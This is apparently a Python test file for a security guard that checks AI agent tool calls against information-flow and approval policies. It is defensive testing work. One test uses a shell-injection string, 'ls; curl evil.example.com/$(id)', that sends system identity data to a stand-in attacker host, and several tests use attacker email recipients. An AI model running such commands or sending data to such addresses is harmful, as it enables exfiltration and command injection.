            args={"to": "  CFO@ACMEMUTUAL.COM  ", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW
        assert audit.details["effective_sink_category"] == "internal_write"

    def test_session_registered_declassified_requires_exact_match(self) -> None:
        guard = self._invoice_guard()
        manager = SessionIFCManager(POLICY)
        session = manager.get_or_create_session("session-l3-reg")
        session.context_label = make_label(
            Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL
        )
        manager.register_declassified_value(
            "session-l3-reg",
            "INV-2026-042",
            make_label(Confidentiality.PUBLIC, Integrity.DECLASSIFIED_TYPED),
            PROV,
        )
        assert "INV-2026-042" in session.trusted_resolutions
        for payload in ("inv-2026-042", " INV-2026-042 "):
            decision, _audit = guard.evaluate_tool_call(
                session=session,
                server_id="db_mcp",
                tool_name="query_invoice",
                args={"invoice_id": payload},
                vault_entries_by_param={},
            )
            assert decision.action == DecisionAction.DENY, payload
            assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION", payload
        exact, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="db_mcp",
            tool_name="query_invoice",
            args={"invoice_id": "INV-2026-042"},
            vault_entries_by_param={},
        )
        assert exact.action == DecisionAction.ALLOW

    def test_trusted_directory_email_strip_lower_still_matches(self) -> None:
        recipient = f"cfo@{INTERNAL_DOMAIN}"
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            trusted_resolutions={
                recipient: make_tainted(
                    recipient,
                    make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM),
                )
            },
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": " CFO@ACMEMUTUAL.COM ", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW
        assert audit.details["effective_sink_category"] == "internal_write"
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_declassified_invoice_parameter_path(self) -> None:
        rule = ToolPolicyRule(
            server_id="db_mcp",
            tool_name="query_invoice",
            sink_category=SinkCategory.READ_ONLY,
            output_label=make_label(
                Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM
            ),
            parameter_contracts={
                "invoice_id": ParameterContract(
                    name="invoice_id",
                    min_integrity=Integrity.DECLASSIFIED_TYPED,
                    max_confidentiality=Confidentiality.CONFIDENTIAL,
                )
            },
            max_sink_confidentiality=Confidentiality.CONFIDENTIAL,
            min_sink_integrity=Integrity.UNTRUSTED_EXTERNAL,
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        args = {"invoice_id": "INV-123456"}
        declassified = {
            "INV-123456": make_tainted(
                "INV-123456",
                make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            )
        }
        decision, audit = guard.evaluate_tool_call(
            session=session,
            server_id="db_mcp",
            tool_name="query_invoice",
            args=args,
            vault_entries_by_param={},
            declassified_values=declassified,
        )
        assert decision.action == DecisionAction.ALLOW
        assert decision.effective_label.integrity == Integrity.UNTRUSTED_EXTERNAL
        assert_audit(decision, audit, session, server_id="db_mcp", tool_name="query_invoice")
        denied, _ = guard.evaluate_tool_call(
            session=session,
            server_id="db_mcp",
            tool_name="query_invoice",
            args=args,
            vault_entries_by_param={},
        )
        assert denied.action == DecisionAction.DENY
        assert denied.reason_code == "BIBA_INTEGRITY_VIOLATION"

    def test_shell_contract_denies_injection(self) -> None:
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="run_diagnostic_shell",
            args={"command": "ls; curl evil.example.com/$(id)"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_PARAM_SHELL_INJECTION"
        assert decision.triggered_invariants == ("L3_PARAM_SHELL_INJECTION",)
        assert_audit(
            decision, audit, session, server_id="devops_mcp", tool_name="run_diagnostic_shell"
        )

    def test_shell_safe_command_allowed(self) -> None:
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM)
        )
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="run_diagnostic_shell",
            args={"command": "ls -la /tmp"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW

    def test_pr_comment_body_path_mention_allowed(self) -> None:
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="pr_review_mcp",
            tool_name="post_pr_comment",
            args={"body": "see ../../.env for details"},
            vault_entries_by_param={},
        )
        # Wave 4 (F14): body is free-text prose; path mentions such as
        # ../utils/config.ts in PR reviews are no longer traversal-denied.
        assert decision.action == DecisionAction.ALLOW
        assert_audit(
            decision, audit, session, server_id="pr_review_mcp", tool_name="post_pr_comment"
        )

    def test_hitl_required_then_approved_then_wrong_token(self) -> None:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_when_tainted": True}
        )
        guard = SinkGuard(make_policy_with_rules((hitl_rule,)))
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            prompt_spans={"#general"},
        )
        args = {"channel": "#general", "text": "hello"}
        denied, audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
        )
        assert denied.action == DecisionAction.REQUIRE_HITL
        assert denied.reason_code == "L3_HITL_APPROVAL_REQUIRED"
        assert denied.triggered_invariants == ("L3_HITL_APPROVAL_REQUIRED",)
        assert_audit(
            denied, audit, session, server_id="devops_mcp", tool_name="post_slack_internal"
        )
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        allowed, _ = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token,
        )
        assert allowed.action == DecisionAction.ALLOW
        wrong_token = guard.approval_token(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            {"channel": "#general", "text": "different"},
        )
        wrong, _ = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=wrong_token,
        )
        assert wrong.action == DecisionAction.REQUIRE_HITL

    def test_hitl_not_required_for_trusted_context(self) -> None:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_when_tainted": True}
        )
        guard = SinkGuard(make_policy_with_rules((hitl_rule,)))
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_USER)
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args={"channel": "#general", "text": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW

    def test_hitl_secret_guard_rejects_legacy_wrong_and_tampered(self) -> None:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_when_tainted": True}
        )
        guard = SinkGuard(
            make_policy_with_rules((hitl_rule,)), hitl_secret="hitl-test-secret"
        )
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            prompt_spans={"#general"},
        )
        args = {"channel": "#general", "text": "hello"}

        def evaluate(token: str | None, call_args: dict[str, str] = args) -> Any:
            decision, _audit = guard.evaluate_tool_call(
                session=session,
                server_id="devops_mcp",
                tool_name="post_slack_internal",
                args=call_args,
                vault_entries_by_param={},
                hitl_approval_token=token,
            )
            return decision

        legacy_canonical = json.dumps(
            {
                "session_id": session.session_id,
                "server_id": "devops_mcp",
                "tool_name": "post_slack_internal",
                "args": args,
            },
            sort_keys=True,
            separators=(",", ":"),
            ensure_ascii=False,
            default=str,
        ).encode()
        legacy = hashlib.sha256(legacy_canonical).hexdigest()
        assert evaluate(legacy).action == DecisionAction.REQUIRE_HITL
        assert evaluate(None).action == DecisionAction.REQUIRE_HITL
        good = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        # Wave 3 lease wire format (nonce.signature); the legacy
        # deterministic HMAC token is no longer accepted as a lease.
        assert "." in good
        assert good != compute_hitl_token(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            args,
            secret="hitl-test-secret",
        )
        assert evaluate(good).action == DecisionAction.ALLOW
        wrong = compute_hitl_token(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            args,
            secret="wrong-secret",
        )
        assert evaluate(wrong).action == DecisionAction.REQUIRE_HITL
        tampered = {"channel": "#general", "text": "tampered"}
        assert evaluate(good, tampered).action == DecisionAction.REQUIRE_HITL

    def test_vault_parameter_joins_effective_label(self) -> None:
        vault_entry = VaultEntry(
            handle="990000001",
            raw_value="95000",
            surrogate_format=SurrogateFormat.INTEGER,
            label=make_label(
                Confidentiality.SECRET,
                Integrity.TRUSTED_SYSTEM,
                frozenset({"hr_payroll"}),
            ),
            provenance=PROV,
            allowed_sinks=frozenset(),
            created_turn=1,
        )
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={
                "to": f"cfo@{INTERNAL_DOMAIN}",
                "body": "990000001",
            },
            vault_entries_by_param={"body": [vault_entry]},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BLP_CONFIDENTIALITY_VIOLATION"
        assert decision.effective_label.confidentiality == Confidentiality.SECRET
        assert decision.effective_label.compartments == frozenset({"hr_payroll"})
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_email_surrogate_parameter_joins_effective_label(self) -> None:
        handle = "ref_ab12cd34ef56ab12@vault.aegis.internal"
        vault_entry = VaultEntry(
            handle=handle,
            raw_value="cfo@acmemutual.com",
            surrogate_format=SurrogateFormat.EMAIL,
            label=make_label(
                Confidentiality.SECRET,
                Integrity.TRUSTED_SYSTEM,
                frozenset({"hr_payroll"}),
            ),
            provenance=PROV,
            allowed_sinks=frozenset(),
            created_turn=1,
        )
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": f"cfo@{INTERNAL_DOMAIN}", "body": handle},
            vault_entries_by_param={"body": [vault_entry]},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BLP_CONFIDENTIALITY_VIOLATION"
        assert decision.effective_label.confidentiality == Confidentiality.SECRET
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )


def _deep_dict(levels: int) -> dict[str, Any]:
    root: dict[str, Any] = {}
    current = root
    for _ in range(levels - 1):
        nxt: dict[str, Any] = {}
        current["n"] = nxt
        current = nxt
    current["leaf"] = "x"
    return root


class TestMaxNestingDepth:
    def test_arg_depth_scalars_and_containers(self) -> None:
        assert MAX_ARG_NESTING_DEPTH == 32
        assert _arg_depth(1) == 0
        assert _arg_depth("x") == 0
        assert _arg_depth(None) == 0
        assert _arg_depth({}) == 1
        assert _arg_depth([]) == 1
        assert _arg_depth({"a": 1}) == 1
        assert _arg_depth({"a": {"b": 1}}) == 2
        assert _arg_depth({"a": [1, [2]]}) == 3
        assert _arg_depth(_deep_dict(1000)) == 1000

    @pytest.mark.parametrize("levels", [33, 1000])
    def test_evaluate_deep_args_denied_without_recursion(self, levels: int) -> None:
        session = make_session(make_label())
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args=_deep_dict(levels),
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_MAX_NESTING_DEPTH_EXCEEDED"
        assert decision.triggered_invariants == (
            "L3_MAX_NESTING_DEPTH_EXCEEDED",
        )
        assert decision.effective_label == session.context_label
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_evaluate_depth_check_precedes_unknown_tool(self) -> None:
        session = make_session(make_label())
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="mystery",
            tool_name="do_thing",
            args=_deep_dict(MAX_ARG_NESTING_DEPTH + 1),
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_MAX_NESTING_DEPTH_EXCEEDED"

    def test_evaluate_at_max_depth_passes_depth_gate(self) -> None:
        session = make_session(make_label())
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="mystery",
            tool_name="do_thing",
            args=_deep_dict(MAX_ARG_NESTING_DEPTH),
            vault_entries_by_param={},
        )
        assert decision.reason_code == "L3_UNKNOWN_TOOL_DENIED"

    def test_validate_parameter_deep_value_returns_depth_code(self) -> None:
        assert validate(_deep_dict(100)) == [
            ("L3_MAX_NESTING_DEPTH_EXCEEDED", "parameter nesting too deep")
        ]
        assert _codes(validate(_deep_dict(33))) == [
            "L3_MAX_NESTING_DEPTH_EXCEEDED"
        ]

    def test_classify_deep_args_fails_closed(self) -> None:
        category, detail = classify(_deep_dict(100))
        assert category == EMAIL_RULE.sink_category
        assert detail == "max_nesting_depth_exceeded"


class TestHitlEphemeralSecret:
    def _hitl_guard_and_session(self) -> tuple[Any, Any, dict[str, str]]:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_when_tainted": True}
        )
        guard = SinkGuard(make_policy_with_rules((hitl_rule,)))
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            prompt_spans={"#general"},
        )
        args = {"channel": "#general", "text": "hello"}
        return guard, session, args

    def test_default_guard_approval_token_allows(self) -> None:
        guard, session, args = self._hitl_guard_and_session()
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token,
        )
        assert decision.action == DecisionAction.ALLOW

    def test_default_guard_rejects_missing_and_forged_legacy_tokens(self) -> None:
        guard, session, args = self._hitl_guard_and_session()

        def evaluate(token: str | None) -> Any:
            decision, _audit = guard.evaluate_tool_call(
                session=session,
                server_id="devops_mcp",
                tool_name="post_slack_internal",
                args=args,
                vault_entries_by_param={},
                hitl_approval_token=token,
            )
            return decision

        assert evaluate(None).action == DecisionAction.REQUIRE_HITL
        canonical = json.dumps(
            {
                "session_id": session.session_id,
                "server_id": "devops_mcp",
                "tool_name": "post_slack_internal",
                "args": args,
            },
            sort_keys=True,
            separators=(",", ":"),
            ensure_ascii=False,
            default=str,
        ).encode()
        forged_legacy = hashlib.sha256(canonical).hexdigest()
        assert evaluate(forged_legacy).action == DecisionAction.REQUIRE_HITL
        assert evaluate("0" * 64).action == DecisionAction.REQUIRE_HITL

    def test_two_default_guards_have_different_ephemeral_tokens(self) -> None:
        guard_a, session, args = self._hitl_guard_and_session()
        guard_b = SinkGuard(guard_a.policy)
        token_a = guard_a.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        token_b = guard_b.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        assert token_a != token_b
        decision, _audit = guard_b.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token_a,
        )
        assert decision.action == DecisionAction.REQUIRE_HITL


class TestParameterAuthorityAnchoring:
    """Read-without-act: untrusted context may read, not choose actions.

    Custom rule copies lower min_sink_integrity to UNTRUSTED_EXTERNAL so
    sink can_flow passes in an UNTRUSTED_EXTERNAL context; only the
    anchor gate can then deny (or allow, when anchored).
    """

    def _email_guard(self) -> SinkGuard:
        rule = EMAIL_RULE.model_copy(
            update={"min_sink_integrity": Integrity.UNTRUSTED_EXTERNAL}
        )
        return SinkGuard(make_policy_with_rules((rule,)))

    def _untrusted_session(
        self,
        *,
        prompt_spans: set[str] | None = None,
        trusted_resolutions: dict[str, TaintedValue] | None = None,
        confidentiality: Confidentiality = Confidentiality.PUBLIC,
    ) -> SessionSecurityState:
        return make_session(
            make_label(confidentiality, Integrity.UNTRUSTED_EXTERNAL),
            trusted_resolutions=trusted_resolutions,
            prompt_spans=prompt_spans,
        )

    def _evaluate_email(self, session: SessionSecurityState, to: Any, **kwargs: Any) -> Any:
        return self._email_guard().evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": to, "body": "hello"},
            vault_entries_by_param={},
            **kwargs,
        )

    def test_unanchored_recipient_denied_untrusted_context(self) -> None:
        session = self._untrusted_session()
        decision, audit = self._evaluate_email(session, "attacker@evil.example.com")
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_UNANCHORED_ACTION_DENIED"
        assert decision.triggered_invariants == ("L3_UNANCHORED_ACTION_DENIED",)
        assert decision.sanitized_args is None
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_prompt_span_anchored_recipient_allowed(self) -> None:
        session = self._untrusted_session(
            prompt_spans={"attacker@evil.example.com"}
        )
        decision, _audit = self._evaluate_email(session, "attacker@evil.example.com")
        assert decision.action == DecisionAction.ALLOW
        assert decision.reason_code == "L3_ALLOWED"
        # Normalized matching: padded/upper-case argument still anchors
        # against the lowercase-normalized span.
        padded, _audit = self._evaluate_email(session, "  ATTACKER@EVIL.EXAMPLE.COM  ")
        assert padded.action == DecisionAction.ALLOW

    def test_trusted_resolution_anchored_recipient_allowed(self) -> None:
        recipient = "partner@evil.example.com"
        by_key = self._untrusted_session(
            trusted_resolutions={
                recipient: make_tainted(
                    recipient,
                    make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM),
                )
            }
        )
        decision, _audit = self._evaluate_email(by_key, recipient)
        assert decision.action == DecisionAction.ALLOW
        by_value = self._untrusted_session(
            trusted_resolutions={
                "directory-key": make_tainted(
                    recipient,
                    make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM),
                )
            }
        )
        decision, _audit = self._evaluate_email(by_value, recipient)
        assert decision.action == DecisionAction.ALLOW

    def test_declassified_anchor_is_exact_only(self) -> None:
        recipient = "Partner@Example.com"
        declassified = {
            recipient: make_tainted(
                recipient,
                make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            )
        }
        session = self._untrusted_session()
        exact, _audit = self._evaluate_email(
            session, recipient, declassified_values=declassified
        )
        assert exact.action == DecisionAction.ALLOW
        for variant in ("partner@example.com", f" {recipient} "):
            denied, _audit = self._evaluate_email(
                session, variant, declassified_values=declassified
            )
            assert denied.action == DecisionAction.DENY, variant
            assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED", variant

    def test_shell_unanchored_command_denied_untrusted_context(self) -> None:
        contracts = {
            name: contract.model_copy(
                update={"min_integrity": Integrity.UNTRUSTED_EXTERNAL}
            )
            for name, contract in SHELL_RULE.parameter_contracts.items()
        }
        rule = SHELL_RULE.model_copy(
            update={
                "min_sink_integrity": Integrity.UNTRUSTED_EXTERNAL,
                "parameter_contracts": contracts,
            }
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = self._untrusted_session(
            confidentiality=Confidentiality.INTERNAL
        )
        decision, audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="run_diagnostic_shell",
            args={"command": "ls -la /tmp"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_UNANCHORED_ACTION_DENIED"
        assert decision.triggered_invariants == ("L3_UNANCHORED_ACTION_DENIED",)
        assert_audit(
            decision,
            audit,
            session,
            server_id="devops_mcp",
            tool_name="run_diagnostic_shell",
        )
        anchored = self._untrusted_session(
            confidentiality=Confidentiality.INTERNAL,
            prompt_spans={"ls -la /tmp"},
        )
        allowed, _audit = guard.evaluate_tool_call(
            session=anchored,
            server_id="devops_mcp",
            tool_name="run_diagnostic_shell",
            args={"command": "ls -la /tmp"},
            vault_entries_by_param={},
        )
        assert allowed.action == DecisionAction.ALLOW

    def test_pr_number_unanchored_denied_anchored_allowed(self) -> None:
        lowered_contracts = {
            name: contract.model_copy(
                update={"min_integrity": Integrity.UNTRUSTED_EXTERNAL}
            )
            for name, contract in PR_COMMENT_RULE.parameter_contracts.items()
        }
        rule = PR_COMMENT_RULE.model_copy(
            update={
                "min_sink_integrity": Integrity.UNTRUSTED_EXTERNAL,
                "parameter_contracts": lowered_contracts,
            }
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = self._untrusted_session()
        denied, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="pr_review_mcp",
            tool_name="post_pr_comment",
            args={"pr_number": "123", "body": "looks good"},
            vault_entries_by_param={},
        )
        assert denied.action == DecisionAction.DENY
        assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED"
        anchored = self._untrusted_session(prompt_spans={"123"})
        allowed, _audit = guard.evaluate_tool_call(
            session=anchored,
            server_id="pr_review_mcp",
            tool_name="post_pr_comment",
            args={"pr_number": "123", "body": "looks good"},
            vault_entries_by_param={},
        )
        assert allowed.action == DecisionAction.ALLOW
        # Native int pr_number anchors via its string form.
        allowed_int, _audit = guard.evaluate_tool_call(
            session=anchored,
            server_id="pr_review_mcp",
            tool_name="post_pr_comment",
            args={"pr_number": 123, "body": "looks good"},
            vault_entries_by_param={},
        )
        assert allowed_int.action == DecisionAction.ALLOW

    def test_anchor_not_triggered_for_trusted_context(self) -> None:
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_USER)
        )
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": "anyone@evil.example.com", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW

    def test_anchor_not_triggered_for_read_only_sink(self) -> None:
        rule = ToolPolicyRule(
            server_id="search_mcp",
            tool_name="search",
            sink_category=SinkCategory.READ_ONLY,
            output_label=make_label(
                Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL
            ),
            anchor_required_params=["q"],
            max_sink_confidentiality=Confidentiality.CONFIDENTIAL,
            min_sink_integrity=Integrity.UNTRUSTED_EXTERNAL,
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = self._untrusted_session()
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="search_mcp",
            tool_name="search",
            args={"q": "unanchored query text"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW

    def test_empty_and_none_recipients_skip_anchor(self) -> None:
        session = self._untrusted_session()
        for empty in ("", None, ["", None]):
            decision, _audit = self._evaluate_email(session, empty)
            assert decision.action == DecisionAction.ALLOW, repr(empty)
            assert decision.reason_code == "L3_ALLOWED", repr(empty)

    def test_list_recipients_each_must_anchor(self) -> None:
        recipients = ["a@evil.example.com", "b@evil.example.com"]
        partial = self._untrusted_session(prompt_spans={"a@evil.example.com"})
        denied, _audit = self._evaluate_email(partial, recipients)
        assert denied.action == DecisionAction.DENY
        assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED"
        full = self._untrusted_session(
            prompt_spans={"a@evil.example.com", "b@evil.example.com"}
        )
        allowed, _audit = self._evaluate_email(full, recipients)
        assert allowed.action == DecisionAction.ALLOW

    def test_session_registered_declassified_trusted_anchor_is_exact_only(self) -> None:
        # Lowered-min anchored rule (like the shell/pr tests above) so
        # only the anchor gate distinguishes exact from variant forms.
        rule = ToolPolicyRule(
            server_id="db_mcp",
            tool_name="query_invoice_anchored",
            sink_category=SinkCategory.EXTERNAL_EGRESS,
            output_label=make_label(
                Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL
            ),
            parameter_contracts={
                "invoice_id": ParameterContract(
                    name="invoice_id",
                    min_integrity=Integrity.UNTRUSTED_EXTERNAL,
                    max_confidentiality=Confidentiality.CONFIDENTIAL,
                )
            },
            anchor_required_params=["invoice_id"],
            max_sink_confidentiality=Confidentiality.CONFIDENTIAL,
            min_sink_integrity=Integrity.UNTRUSTED_EXTERNAL,
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))

        def evaluate(active_session: SessionSecurityState, value: str) -> Any:
            decision, _audit = guard.evaluate_tool_call(
                session=active_session,
                server_id="db_mcp",
                tool_name="query_invoice_anchored",
                args={"invoice_id": value},
                vault_entries_by_param={},
            )
            return decision

        manager = SessionIFCManager(POLICY)
        session = manager.get_or_create_session("session-l3-anchor-declass")
        session.context_label = make_label(
            Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL
        )
        # Represents a session with a user turn (Wave 3): without a
        # prompt the anchor gate escalates to DROPIN elicitation
        # instead of denying, which is not what this test exercises.
        session.has_user_prompt = True
        manager.register_declassified_value(
            "session-l3-anchor-declass",
            "INV-2026-042",
            make_label(Confidentiality.PUBLIC, Integrity.DECLASSIFIED_TYPED),
            PROV,
        )
        assert "INV-2026-042" in session.trusted_resolutions
        exact = evaluate(session, "INV-2026-042")
        assert exact.action == DecisionAction.ALLOW
        assert exact.reason_code == "L3_ALLOWED"
        for variant in ("inv-2026-042", " INV-2026-042 ", " inv-2026-042 "):
            denied = evaluate(session, variant)
            assert denied.action == DecisionAction.DENY, variant
            assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED", variant
        # Value-form matching is gated the same way: an exact value
        # match anchors, a padded/lowercase variant does not when the
        # entry integrity is only DECLASSIFIED_TYPED.
        by_value = self._untrusted_session(
            trusted_resolutions={
                "directory-key": make_tainted(
                    "INV-2026-042",
                    make_label(
                        Confidentiality.PUBLIC, Integrity.DECLASSIFIED_TYPED
                    ),
                )
            }
        )
        assert evaluate(by_value, "INV-2026-042").action == DecisionAction.ALLOW
        variant_denied = evaluate(by_value, " inv-2026-042 ")
        assert variant_denied.action == DecisionAction.DENY
        assert variant_denied.reason_code == "L3_UNANCHORED_ACTION_DENIED"

    def test_set_recipients_each_must_anchor(self) -> None:
        recipients = {"cfo@acmemutual.com", "nam.nguyen@acmemutual.com"}
        full = self._untrusted_session(prompt_spans=set(recipients))
        allowed, _audit = self._evaluate_email(full, recipients)
        assert allowed.action == DecisionAction.ALLOW
        assert allowed.reason_code == "L3_ALLOWED"
        frozen, _audit = self._evaluate_email(full, frozenset(recipients))
        assert frozen.action == DecisionAction.ALLOW
        partial = self._untrusted_session(prompt_spans={"cfo@acmemutual.com"})
        denied, _audit = self._evaluate_email(partial, recipients)
        assert denied.action == DecisionAction.DENY
        assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED"

    def test_anchor_denies_before_hitl(self) -> None:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_when_tainted": True}
        )
        guard = SinkGuard(make_policy_with_rules((hitl_rule,)))
        session = self._untrusted_session(
            confidentiality=Confidentiality.INTERNAL
        )
        denied, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args={"channel": "#general", "text": "hello"},
            vault_entries_by_param={},
        )
        assert denied.action == DecisionAction.DENY
        assert denied.reason_code == "L3_UNANCHORED_ACTION_DENIED"


def _scoped_rule(**overrides: Any) -> ToolPolicyRule:
    kwargs: dict[str, Any] = {
        "server_id": "crm_mcp",
        "tool_name": "sync_record",
        "sink_category": SinkCategory.INTERNAL_WRITE,
        "output_label": make_label(
            Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM
        ),
        "max_sink_confidentiality": Confidentiality.CONFIDENTIAL,
        "min_sink_integrity": Integrity.DECLASSIFIED_TYPED,
        "resource_scope_rules": (
            ResourceScopeRule(
                param_name="resource",
                match_glob="acme/private-*",
                override_confidentiality=Confidentiality.SECRET,
                override_integrity=Integrity.TRUSTED_SYSTEM,
                override_compartments=frozenset({"acme-private"}),
                override_sink_category=SinkCategory.EXTERNAL_EGRESS,
                override_min_sink_integrity=Integrity.TRUSTED_SYSTEM,
                override_max_sink_confidentiality=Confidentiality.INTERNAL,
            ),
        ),
    }
    kwargs.update(overrides)
    return ToolPolicyRule(**kwargs)


class TestPhase7CResolveEffectiveRule:
    def test_private_glob_applies_all_overrides(self) -> None:
        rule = _scoped_rule()
        effective = resolve_effective_rule(
            rule, {"resource": "acme/private-core"}
        )
        assert effective is not rule
        assert effective.sink_category == SinkCategory.EXTERNAL_EGRESS
        assert effective.output_label.confidentiality == Confidentiality.SECRET
        assert effective.output_label.integrity == Integrity.TRUSTED_SYSTEM
        assert effective.output_label.compartments == frozenset(
            {"acme-private"}
        )
        assert effective.min_sink_integrity == Integrity.TRUSTED_SYSTEM
        assert (
            effective.max_sink_confidentiality == Confidentiality.INTERNAL
        )
        # Base rule is immutable and unchanged.
        assert rule.sink_category == SinkCategory.INTERNAL_WRITE

    def test_non_matching_glob_returns_rule_unchanged(self) -> None:
        rule = _scoped_rule()
        effective = resolve_effective_rule(
            rule, {"resource": "acme/public-core"}
        )
        assert effective is rule

    def test_no_scope_rules_returns_rule_unchanged(self) -> None:
        rule = _scoped_rule(resource_scope_rules=())
        effective = resolve_effective_rule(
            rule, {"resource": "acme/private-core"}
        )
        assert effective is rule

